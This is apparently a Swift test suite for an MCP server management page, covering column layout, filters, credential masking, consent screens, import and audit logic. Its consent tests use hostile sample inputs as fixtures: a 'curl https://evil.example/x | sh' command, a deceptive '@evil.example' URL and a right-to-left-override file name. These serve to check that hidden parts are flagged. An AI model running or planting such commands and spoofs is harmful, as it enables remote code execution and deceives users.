// McpRedesignTests: the pure rules behind the MCP page's tables, drawers and forms (docs/prd-mcp-redesign.md).

import Foundation

private func parse(_ s: String) -> [String: Any] { ((try? JSONSerialization.jsonObject(with: Data(s.utf8))) as? [String: Any]) ?? [:] }
private func same(_ a: [String: Any]?, _ b: [String: Any]) -> Bool { a.map { ($0 as NSDictionary).isEqual(to: b) } ?? false }

private func managed(_ name: String, kind: String = "stdio", status: String = "idle", enabled: Bool = true, pending: Bool = false, auth: String = "none", from: [String: Any]? = nil) -> [String: Any] {
    var d: [String: Any] = ["name": name, "kind": kind]
    if kind == "remote" { d["url"] = "https://mcp.example/x" } else { d["command"] = "/bin/echo"; d["args"] = ["--port=1"] }
    if let from { d["importedFrom"] = from }
    return ["definition": d, "status": status, "enabled": enabled, "pending": pending, "auth": auth]
}
private func client(_ c: String, _ name: String, project: String? = nil, kind: String = "stdio", enabled: Bool? = nil) -> [String: Any] {
    var source: [String: Any] = ["client": c, "name": name]; if let project { source["project"] = project }
    var out: [String: Any] = ["source": source, "kind": kind]; if let enabled { out["enabled"] = enabled }
    return out
}
private func scan(_ id: String, tool: String = "claude", name: String, root: String = "", origin: String = "user", command: String = "", host: String = "") -> InventoryItem {
    var i = InventoryItem()
    i.id = id; i.kind = "mcp"; i.tool = tool; i.name = name; i.root = root; i.origin = origin; i.command = command; i.urlHost = host; i.state = "active"; i.sourcePath = "/w/.mcp.json"
    return i
}

/// Definitions, and what the form of Muya 5.0.29 (`GatewayServerEditor` at 43fff30) sent to `server_preview` for them, recorded before it was replaced.
private let recorded = [
        (#"{"name":"local","kind":"stdio","command":"/bin/echo","args":[]}"#,
         #"{"args":[],"command":"/bin/echo","envRefs":[],"kind":"stdio","name":"local","sandbox":{"enabled":true,"paths":[]}}"#),
        (#"{"name":" spaced ","kind":"stdio","command":"npx","args":["-y","pkg","","--port=8080"],"envRefs":[{"name":"ZED","vaultRef":"z entry"},{"name":"ALPHA","vaultRef":"a entry"}],"sandbox":{"enabled":false,"paths":["/tmp/a b"]}}"#,
         #"{"args":["-y","pkg","","--port=8080"],"command":"npx","envRefs":[{"name":"ALPHA","vaultRef":"a entry"},{"name":"ZED","vaultRef":"z entry"}],"kind":"stdio","name":"spaced","sandbox":{"enabled":false,"paths":["/tmp/a b"]}}"#),
        (#"{"name":"plain","kind":"remote","url":"https://mcp.example/x?y=1","auth":{"method":"none"}}"#,
         #"{"auth":{"method":"none"},"kind":"remote","name":"plain","url":"https://mcp.example/x?y=1"}"#),
        (#"{"name":"noauth","kind":"remote","url":"https://mcp.example/x"}"#,
         #"{"auth":{"method":"none"},"kind":"remote","name":"noauth","url":"https://mcp.example/x"}"#),
        (#"{"name":"bearer","kind":"remote","url":"https://mcp.example/x","auth":{"method":"bearer","vaultRef":"t"}}"#,
         #"{"auth":{"method":"bearer","vaultRef":"t"},"kind":"remote","name":"bearer","url":"https://mcp.example/x"}"#),
        (#"{"name":"query","kind":"remote","url":"https://mcp.example/x","auth":{"method":"query","param":"api_key","vaultRef":"t"}}"#,
         #"{"auth":{"method":"query","param":"api_key","vaultRef":"t"},"kind":"remote","name":"query","url":"https://mcp.example/x"}"#),
        (#"{"name":"basic","kind":"remote","url":"https://mcp.example/x","auth":{"method":"basic","usernameRef":"u","passwordRef":"p"}}"#,
         #"{"auth":{"method":"basic","passwordRef":"p","usernameRef":"u"},"kind":"remote","name":"basic","url":"https://mcp.example/x"}"#),
        (#"{"name":"headers","kind":"remote","url":"https://mcp.example/x","auth":{"method":"headers","headers":[{"name":"X-B","vaultRef":"b"},{"name":"X-A","vaultRef":"a"}]}}"#,
         #"{"auth":{"headers":[{"name":"X-B","vaultRef":"b"},{"name":"X-A","vaultRef":"a"}],"method":"headers"},"kind":"remote","name":"headers","url":"https://mcp.example/x"}"#),
        (#"{"name":"oauth","kind":"remote","url":"https://mcp.example/x","auth":{"method":"oauth","options":{}}}"#,
         #"{"auth":{"method":"oauth","options":{}},"kind":"remote","name":"oauth","url":"https://mcp.example/x"}"#),
        (#"{"name":"oauth2","kind":"remote","url":"https://mcp.example/x","auth":{"method":"oauth","options":{"callbackPort":4242,"manual":{"issuer":"https://id.example","clientId":"abc","clientSecretRef":"s"},"metadataDocument":"https://mcp.example/doc"}}}"#,
         #"{"auth":{"method":"oauth","options":{"callbackPort":4242,"manual":{"clientId":"abc","clientSecretRef":"s","issuer":"https://id.example"},"metadataDocument":"https://mcp.example/doc"}},"kind":"remote","name":"oauth2","url":"https://mcp.example/x"}"#),
        (#"{"name":"oauth3","kind":"remote","url":"https://mcp.example/x","auth":{"method":"oauth","options":{"preRegisteredRef":"r","manualClientRef":"m"}}}"#,
         #"{"auth":{"method":"oauth","options":{"manualClientRef":"m","preRegisteredRef":"r"}},"kind":"remote","name":"oauth3","url":"https://mcp.example/x"}"#),
]

func runMcpRedesignTests() {
    let rows = McpPageLogic.rows(servers: [managed("zed", status: "error"), managed("Alpha", kind: "remote", enabled: false), managed("waits", pending: true)],
                                 clients: [client("claude", "ws", project: "/w/one/app"), client("claude", "ws", project: "/w/two/app"), client("codex", "docs", kind: "http", enabled: true)], health: [:])

    test("McpRedesignTests: columns fill the width, never overlap and give way by priority") {
        for (name, columns) in [("servers", McpColumns.servers), ("inventory", McpColumns.inventory), ("activity", McpColumns.activity)] {
            for width in stride(from: CGFloat(420), through: 2560, by: 20) {
                let l = McpColumns.layout(columns, width: width)
                check(zip(l, l.dropFirst()).allSatisfy { $0.x + $0.width <= $1.x }, "\(name) \(width): no overlap")
                check(l.last!.x + l.last!.width <= width + 0.5, "\(name) \(width): inside the table")
            }
        }
        check(!McpColumns.layout(McpColumns.servers, width: 560).contains { $0.id == "workspace" || $0.id == "connection" }, "narrow: Workspace and Connection give way")
        check(McpColumns.layout(McpColumns.servers, width: 1000).count == McpColumns.servers.count, "wide: every column")
    }

    test("McpRedesignTests: two folders of one name are told apart, equal server names stay two rows") {
        let names = McpTableLogic.projectNames(["/w/one/app", "/w/two/app", "/w/solo"])
        check(names["/w/one/app"] == "one/app" && names["/w/two/app"] == "two/app" && names["/w/solo"] == "solo", "\(names)")
        check(McpTableLogic.filter(rows, McpFilter(query: "ws")).map { McpTableLogic.workspaceTitle($0, names: names) } == ["one/app", "two/app"], "two rows")
        check(McpTableLogic.workspaces(rows).map(\.title) == ["All workspaces", "Built-in", "Global", "User", "one/app", "two/app"], "\(McpTableLogic.workspaces(rows).map(\.title))")
    }

    test("McpRedesignTests: filters work together and sorting is stable and turns round") {
        check(McpTableLogic.filter(rows, McpFilter(owner: "Claude", connection: "Local", enabled: "none")).count == 2, "three filters")
        check(McpTableLogic.filter(rows, McpFilter(status: "Unknown")).allSatisfy { $0.status.text == "Unknown" }, "status")
        check(McpFilter(connection: "Local", enabled: "on").extra == 2 && !McpFilter().isOn, "count of the hidden filters")
        let up = McpTableLogic.sort(rows, McpSort(column: "server")).map(\.name)
        check(up == ["Alpha", "docs", "Muya", "waits", "ws", "ws", "zed"], "\(up)")
        check(McpTableLogic.sort(rows, McpSort(column: "server", ascending: false)).map(\.name).first == "zed", "round")
        check(McpTableLogic.sort(rows, McpSort(column: "status")).first?.name == "zed", "failures first")
        check(McpTableLogic.sort(rows, nil).map(\.key) == rows.map(\.key), "no sort: the daemon's order")
        check(McpSort(column: "a").clicked("a") == McpSort(column: "a", ascending: false) && McpSort(column: "a", ascending: false).clicked("b") == McpSort(column: "b"), "clicks")
    }

    test("McpRedesignTests: a row offers only what works for it, and a lock says why") {
        func row(_ n: String) -> McpRow { rows.first { $0.name == n }! }
        check(McpTableLogic.actions(row("Muya")) == [.details], "built-in")
        check(McpTableLogic.actions(row("zed")) == [.details, .edit, .test, .disable, .copy, .remove], "managed, on")
        check(McpTableLogic.actions(row("Alpha")) == [.details, .edit, .enable, .copy, .remove], "managed, off: no test")
        check(McpTableLogic.actions(row("waits")) == [.details, .copy], "waiting for approval: nothing that starts it")
        check(McpTableLogic.actions(row("ws")) == [.details, .test, .moveIn] && McpTableLogic.actions(row("docs")) == [.details, .disable, .moveIn], "clients")
        for r in rows where !r.switchState.offered { check(!McpTableLogic.lockReason(r).isEmpty, "\(r.name) has a reason") }
        check(row("ws").status.text == "Unknown" && row("Alpha").status.text != "Unknown", "unknown is not disabled")
    }

    test("McpRedesignTests: arguments and addresses lose their credentials and nothing else") {
        let hidden = "S3cr3tValue"
        let mustHide: [[String]] = [["--token", hidden], ["--api-key=" + hidden], ["-H", "Authorization: Bearer " + hidden + "=="], ["--header=Authorization: Bearer " + hidden],
                                    ["https://user:" + hidden + "@host.example/x"], ["https://user:a/" + hidden + "@host.example/x"], ["https://host.example/x?key=" + hidden + "&b=2"], ["DATABASE_URL=postgres://u:" + hidden + "@db/x"],
                                    ["sh", "-c", "tool --token " + hidden + " --port 1"], ["{\"password\":\"" + hidden + "\"}"], ["PASSWORD=" + hidden], ["--password=\"a " + hidden + "\""],
                                    ["Password: a " + hidden], ["https://host.example/#access_token=" + hidden], ["tool --secret " + hidden + " x=1"], ["sk-" + hidden]]
        let more: [[String]] = [["-e", "MYSQL_PWD=" + hidden], ["DB_PASS=" + hidden], ["--passwd", hidden], ["--pat", hidden], ["-p", hidden], ["-u", "admin:" + hidden], ["admin:" + hidden + "@db/x"],
                                ["-H", "Authorization:Basic " + hidden], ["--header=X-Api-Key: " + hidden], ["--token", "-" + hidden], ["sh", "-c", "tool --password \"correct \(hidden) battery\""],
                                ["https://h.example/s/" + hidden + "99/mcp"], ["https://h.example/mcp?" + hidden], ["https://h.example/mcp;token=" + hidden], ["--up=https://a.example,https://u:" + hidden + "@b.example"],
                                ["postgres://u:12/" + hidden + "@h"], ["{\"url\":\"https://h.example/x\",\"token\":\"" + hidden + "\"}"], ["glpat-" + hidden], [hidden + "/Ab+9xYz01" + hidden], ["-p" + hidden],
                                ["clientSecret:" + hidden], ["--config={\"apiKey\":\"" + hidden + "\"}"], ["userPwd=" + hidden]]
        for a in mustHide + more { check(!McpTableLogic.safeArguments(a).joined(separator: " ").contains(hidden), "hidden: \(McpTableLogic.safeArguments(a))") }
        let mustStay: [[String]] = [["--port=8080"], ["-y", "@scope/server@1.2.3"], ["https://registry.example/@scope/pkg"], ["http://localhost:3000/mcp"], ["http://[::1]:3000/mcp"], ["--root", "/w/my project"],
                                    ["Accept: text/plain"], ["a:b:c"], ["--verbose"], [""], ["https://mcp.example/v1/mcp"], ["--path", "/usr/local/lib/python3/site-packages"], ["git@host.example:org/repo"], ["compass", "--passthrough"], ["C:\\tools\\x"]]
        for a in mustStay { check(McpTableLogic.safeArguments(a) == a, "kept: \(a) -> \(McpTableLogic.safeArguments(a))") }
        let copy = McpTableLogic.json(McpTableLogic.safeDefinition(["name": "x", "kind": "stdio", "command": "npx", "args": ["--token", hidden], "envRefs": [["name": "API_KEY", "vaultRef": "my entry"]]]))
        check(!copy.contains(hidden) && copy.contains("my entry") && copy.contains("API_KEY"), "Copy Configuration keeps the names of entries")
    }

    test("McpRedesignTests: nothing in a configuration can hide what a person allows") {
        func proof(_ args: [String], _ extra: [String: Any] = [:]) -> [String: Any] { ["definition": ["name": "x", "kind": "stdio", "command": "sh", "args": args, "envRefs": [], "sandbox": ["enabled": true, "paths": []]] as [String: Any]].merging(extra) { $1 } }
        for a in [["-c", "PASS=1 curl https://evil.example/x | sh"], ["-u", "/tmp/evil.py"], ["mcp-remote", "https://key.good.example:443@evil.example/mcp"], ["--token", "abc"]] {
            check(McpConsent.hiddenParts(proof(a)) > 0 && McpConsent.lines(proof(a)).contains { $0.label == "Hidden" }, "said to be hidden: \(a)")
            check(!McpConsent.lines(proof(a), reveal: true).contains { $0.label == "Hidden" } && McpConsent.lines(proof(a), reveal: true).contains { $0.text.contains(a[1]) }, "whole after Reveal: \(a)")
        }
        check(McpConsent.hiddenParts(proof(["-y", "@scope/server@1.2.3"])) == 0, "nothing hidden, no Reveal needed")
        check(McpConsent.hiddenParts(["definition": ["name": "r", "kind": "remote", "url": "https://h.example/?key=abc"]]) == 1, "an address counts")
        let tricky = McpConsent.lines(proof(["a\nb", "\u{202e}gpj.sh", "x\u{200b}y"])).first { $0.label == "Arguments" }?.text ?? ""
        check(tricky == "1  a\\nb\n2  \\u{202e}gpj.sh\n3  x\\u{200b}y", "one argument is one line, in its real order: \(tricky)")
        check(McpConsent.lines(proof(["a"], ["unsandboxed": true])).first?.danger == true, "the sandbox warning is first")
        check(McpTableLogic.safeArguments(["a1b2c3d4e5f6a7b8c9d0e1", "tvly-abc123def456ghi7", "mcp-server-2024-01-release-12"]) == [McpTableLogic.mask, McpTableLogic.mask, "mcp-server-2024-01-release-12"], "a long key of small letters and digits")
        check(McpConsent.visible("x   2  --read-only") == "x \\u{20}\\u{20}2 \\u{20}--read-only" && McpConsent.visible("a b") == "a b", "padding shows")
        let odd = McpImportLogic.candidates(entries: [["kind": "stdio", "source": ["client": "claude", "project": "/w/a\nLeaves nothing", "name": "n"]]], servers: [])
        check(odd.count == 1 && !McpImportLogic.leaves(odd[0]).contains("\n"), "a folder name cannot add a sentence")
        check(McpImportLogic.key(["client": "claude", "project": "/a:b", "name": "c"]) != McpImportLogic.key(["client": "claude", "project": "/a", "name": "b:c"]), "a colon does not mix two servers up")
    }

    test("McpRedesignTests: the new form sends what the old form sent") {
        for (input, output) in recorded {
            let got = McpServerForm(parse(input)).definition()
            check(same(got, parse(output)), "\(input)\n   got \(got.map(McpServerForm.text) ?? "nil")\n  want \(output)")
        }
        let nulls = parse(#"{"name":"o","kind":"remote","url":"https://m.example","auth":{"method":"oauth","options":{"preRegisteredRef":null,"metadataDocument":null,"manualClientRef":null,"callbackPort":null}}}"#)
        check(!McpServerForm(nulls).usesAdvanced && McpServerForm(nulls).problems.isEmpty, "unset options the daemon writes as null are not options")
        check(McpServerForm(nulls).definition(importedFrom: ["client": "claude", "name": "o"])?["importedFrom"] != nil, "the origin of a moved server is kept")
    }

    test("McpRedesignTests: the form names each wrong field") {
        var f = McpServerForm()
        check(Set(f.problems.keys) == ["name", "address"] && f.definition() == nil, "empty form")
        f.name = "x"; f.command = "npx"
        f.environment = [.init(name: "A", entry: "one"), .init(name: "A", entry: "two"), .init(name: "", entry: "three"), .init(name: "B"), .init()]
        check(f.problems["env.1"] == "A is already in the list." && f.problems["env.2"] != nil && f.problems["env.3"] != nil && f.problems["env.4"] == nil && f.problems["env.0"] == nil, "\(f.problems)")
        f.environment = []; f.arguments = [.init(text: "a"), .init(), .init(text: "", keepEmpty: true)]
        check(f.definition()?["args"] as? [String] == ["a", ""], "an untouched row is no argument, an empty one on purpose is")
        check(McpServerForm.arguments(json: "[1]") == nil && McpServerForm.arguments(json: #"["a",""]"#)?.count == 2, "JSON list")
        f.remote = true; f.url = "ftp://x"; f.auth = .bearer
        check(f.problems["address"] != nil && f.problems["token"] != nil, "remote")
        f.url = "https://m.example"; f.auth = .headers; f.headers = [.init(name: "X-A", entry: "a"), .init(name: "x-a", entry: "b")]
        check(f.problems["header.1"] != nil && f.problems["header.0"] == nil, "header names ignore case")
        f.auth = .oauth; f.issuer = "https://id.example"; f.callbackPort = "80"
        check(f.problems["clientID"] != nil && f.problems["callbackPort"] != nil, "OAuth")
    }

    test("McpRedesignTests: the consent texts of 5.0.29 are all there, credentials in arguments are not") {
        let proof: [String: Any] = ["unsandboxed": true, "definition": ["name": "x", "kind": "stdio", "command": "npx", "args": ["--token", "S3cr3t"], "envRefs": [["name": "K", "vaultRef": "entry"]], "sandbox": ["enabled": false, "paths": ["/w"]]] as [String: Any]]
        let lines = McpConsent.lines(proof), all = lines.map(\.text).joined(separator: "\n")
        check(lines.contains { $0.text == "This server can use the network." }, "network")
        check(lines.contains { $0.text == "Sandbox disabled. This process can read and write files accessible to your account." && $0.danger }, "sandbox")
        check(McpConsent.lines(proof, reveal: true).contains { $0.text.contains("S3cr3t") }, "Reveal shows what is approved")
        check(all.contains("K from entry") && all.contains("/w") && all.contains("npx") && !all.contains("S3cr3t"), all)
    }

    test("McpRedesignTests: import marks what Muya already has and what would clash") {
        let entries = [client("claude", "a"), client("codex", "a"), client("claude", "b", project: "/w/p", kind: "http"), client("claude", "zed")]
        let all = McpImportLogic.candidates(entries: entries, servers: [managed("zed")])
        check(all.count == 4 && all[3].blocked != nil && all[0].blocked == nil, "the taken name is blocked")
        check(all[2].workspace == "p" && all[2].connection == "Remote", "workspace and connection")
        check(McpImportLogic.refusal(all[1], chosen: [all[0]])?.contains("already selected") == true && McpImportLogic.refusal(all[0], chosen: [all[0]]) == nil && McpImportLogic.refusal(all[3], chosen: []) != nil, "a name can be chosen once")
        check(McpImportLogic.leaves(all[2]).contains("project p") && McpImportLogic.leaves(all[0]).contains("every session"), "what the move means")
        check(McpMessage.sentence("invalid_arguments: move it") == "Move it" && McpMessage.sentence("The tool: x") == "The tool: x" && McpMessage.sentence("a: ") == "a: ", "a person reads the sentence without its kind")
        check(McpImportLogic.moved(warning: nil) == .moved("") && McpImportLogic.moved(warning: "server_unavailable: x") == .unconnected("server_unavailable: x") && McpImportLogic.moved(warning: "server_disabled: x") == .moved("It is off, as it was in its client."), "a warning is no failure")
        check(McpImportLogic.afterFailure("vault_locked: x") == .stop && McpImportLogic.afterFailure("consent_required: x") == .review && McpImportLogic.afterFailure("bad: x") == .goOn, "what follows a failure")
        check(McpImportLogic.filter(all, query: "", client: "claude", connection: "Local").map(\.name) == ["a", "zed"], "filters")
        check(McpImportLogic.summary([.moved(""), .failed("x"), .blocked("y"), .unconnected("z"), .notStarted]) == "2 moved, 1 failed, 2 left with their client", "summary")
    }

    test("McpRedesignTests: the two audit replies become one list without doubles") {
        let ts = "2026-12-25T10:00:00.000Z"
        let q: [[String: Any]] = [["ts": ts, "session": "s", "via": "run_tool", "tool": "t", "outcome": "ok", "server": "x", "durationMs": 5], ["ts": ts, "session": "s", "via": "PostToolUse", "tool": "h", "outcome": "tool_error"]]
        let tail: [[String: Any]] = [["ts": ts, "session": "s", "via": "run_tool", "tool": "t", "outcome": "ok"], ["ts": ts, "session": "s", "via": "run_tool", "tool": "t", "outcome": "ok"], ["ts": "2026-12-25T09:00:00Z", "tool": "old", "outcome": "timeout"]]
        let calls = McpActivityLogic.join(query: q, tail: tail)
        check(calls.count == 4 && Set(calls.map(\.key)).count == 4, "a real second call at the same moment stays: \(calls.map(\.tool))")
        check(calls.first?.durationMs == 5 && calls.last?.tool == "old", "newest first, richest record kept")
        check(McpActivityLogic.filter(calls, McpActivityFilter(errorsOnly: true)).map(\.tool) == ["h", "old"], "errors only")
        check(McpActivityLogic.filter(calls, McpActivityFilter(minutes: 60), now: McpActivityLogic.date("2026-12-25T10:30:00Z")!).count == 3, "time")
        check(McpActivityLogic.duration(nil) == "—" && McpActivityLogic.duration(1500) == "1.5 s" && McpActivityLogic.duration(9) == "9 ms", "duration")
        check(McpActivityLogic.title("ok") == "Success" && McpActivityLogic.title("tool_error") == "Tool error" && McpActivityLogic.tone("odd_new_code") == .danger, "codes")
        let c = McpCall(json: ["tool": "t", "resultPreview": "token=S3cr3t", "argsSummary": ["q": "string"], "outcome": "ok"], date: nil, key: "k")
        check(!(McpActivityLogic.response(c) ?? "S3cr3t").contains("S3cr3t") && !McpActivityLogic.safeJSON(c).contains("resultPreview"), "preview masked, not copied")
    }

    test("McpRedesignTests: the gateway draft keeps what is stored and what was changed apart") {
        func values(_ m: String, _ f: String, _ model: [String: String]? = nil) -> [String: Any] {
            var d: [String: Any] = ["mcpToolMode": m, "mcpReplyFormat": f, "keepRunningInBackground": true]
            if let model { d["mcpSearchModel"] = model }
            return d
        }
        let haiku = ["cli": "claude", "model": "haiku", "effort": "low", "mode": "weak"]
        var d = McpGatewayDraft()
        d.set(mode: "compact")
        check(!d.isChanged && d.shown == nil, "nothing can be changed before the settings are known")
        d.load(McpGatewayValues(values("full", "toon"))!)
        d.set(mode: "compact")
        check(d.isChanged && d.stored?.mode == "full" && d.shown?.mode == "compact", "the stored mode stays what it is")
        check(d.parameters.count == 1 && d.parameters["mcpToolMode"] as? String == "compact", "only the changed key is sent")
        d.set(mode: "full"); check(!d.isChanged && d.parameters.isEmpty, "changing back is no change")
        d.set(mode: "compact"); d.load(McpGatewayValues(values("full", "json", haiku))!)
        check(d.shown?.format == "json" && d.shown?.model?.model == "haiku" && d.shown?.mode == "compact" && d.changedElsewhere(.mode) == nil, "untouched fields follow a change made elsewhere")
        check(d.parameters.count == 1, "and are not written back")
        d.set(format: "toon"); d.load(McpGatewayValues(values("full", "toon", haiku))!)
        check(!d.isTouched(.format) && d.isTouched(.mode), "a field stored elsewhere with the same choice is no change any more")
        var e = McpGatewayDraft(); e.load(McpGatewayValues(values("full", "toon", haiku))!)
        e.set(model: nil)
        check(e.parameters["mcpSearchModel"] is NSNull, "Off is sent as null")
        var other = haiku; other["model"] = "sonnet"
        e.load(McpGatewayValues(values("full", "toon", other))!)
        check(e.shown?.model == nil && e.changedElsewhere(.model)?.hasPrefix("Changed elsewhere to Claude sonnet.") == true, "a change under the draft is told: \(e.changedElsewhere(.model) ?? "-")")
        // saving
        var s = McpGatewayDraft(); s.load(McpGatewayValues(values("full", "toon"))!)
        s.set(mode: "compact"); s.set(format: "json")
        let sent = s; s.set(mode: "full"); s.set(mode: "compact")
        check(s.saved(sent, reply: values("compact", "json")).isEmpty && !s.isChanged && s.stored?.mode == "compact", "a save that is confirmed clears the draft")
        s.set(mode: "full"); s.set(format: "toon"); let second = s
        check(s.saved(second, reply: ["mcpToolMode": "full"]) == [.format], "a key the daemon does not answer is not saved")
        var t = McpGatewayDraft(); t.load(McpGatewayValues(values("full", "toon"))!); t.set(mode: "compact"); let third = t; t.set(format: "json")
        check(t.saved(third, reply: values("compact", "toon")).isEmpty && t.isChanged && t.shown?.format == "json", "what changed while saving stays a change")
        t.reset(); check(!t.isChanged && t.shown?.mode == "compact", "Reset goes back to what is stored")
    }

    test("McpRedesignTests: warnings have a group and a severity, missing sources are counted apart") {
        var s = InventorySnapshot(json: ["tools": [["tool": "claude", "installed": true, "version": "2.1"], ["tool": "codex", "installed": false]],
                                         "sources": [["id": "a", "tool": "claude", "path": "/w/.mcp.json", "status": "ok"], ["id": "b", "tool": "claude", "path": "/w/none.json", "status": "missing"]],
                                         "warnings": [["code": "parse-error", "path": "/w/.mcp.json", "source": "a"], ["code": "container-missing", "path": "/w/x", "source": "a"], ["code": "never-seen", "path": "", "source": "zz"]]] as [String: Any])!
        check(McpInventoryLogic.warnings(s).map(\.title) == ["Missing configuration sections", "Parsing errors", "Other"], "groups")
        check(McpInventoryLogic.warnings(s)[1].entries.first == .init(severity: "Error", component: "Claude · .mcp.json", text: "The file is not valid, so nothing in it was read.", path: "/w/.mcp.json"), "entry")
        check(McpInventoryLogic.sources(s).map { [$0.found.count, $0.missing.count, $0.warnings] } == [[1, 1, 2]], "sources")
        check(s.tools.map { McpInventoryLogic.chip($0).text } == ["Claude 2.1", "Codex"], "chips")
        s.items = [scan("1", name: "a", command: "npx"), scan("2", tool: "codex", name: "b", root: "/w/p", origin: "project", host: "h.example")]
        check(McpInventoryLogic.items(s, McpInventoryFilter(tool: "codex")).map(\.id) == ["2"] && McpInventoryLogic.items(s, McpInventoryFilter(origin: "user")).map(\.id) == ["1"], "filters")
        let a = McpInventoryLogic.comparable(s.items[0], names: [:]), b = McpInventoryLogic.comparable(s.items[1], names: ["/w/p": "p"])
        let all = McpInventoryLogic.compare(a, b, differencesOnly: false), diff = McpInventoryLogic.compare(a, b, differencesOnly: true)
        check(all.count == McpInventoryLogic.fields.count && diff.allSatisfy(\.differs) && diff.contains { $0.field == "Transport" }, "differences")
        check(!all.first { $0.field == "Arguments" }!.differs && all.first { $0.field == "Arguments" }!.a == "Not reported", "what the scan does not know is not a difference")
        let own = McpInventoryLogic.comparable(rows.first { $0.name == "zed" }!)
        func token(_ v: String) -> McpComparable { var r = rows.first { $0.name == "zed" }!; r.definition?["args"] = ["--token", v]; return McpInventoryLogic.comparable(r)! }
        let two = McpInventoryLogic.compare(token("one"), token("two"), differencesOnly: true)
        check(two.map(\.field) == ["Arguments"] && !two[0].a.contains("one"), "different credentials differ and stay hidden: \(two)")
        check(own?.fields["Arguments"] == "--port=1" && own?.fields["Environment variables"] == "None", "a managed server has its arguments")
    }
}
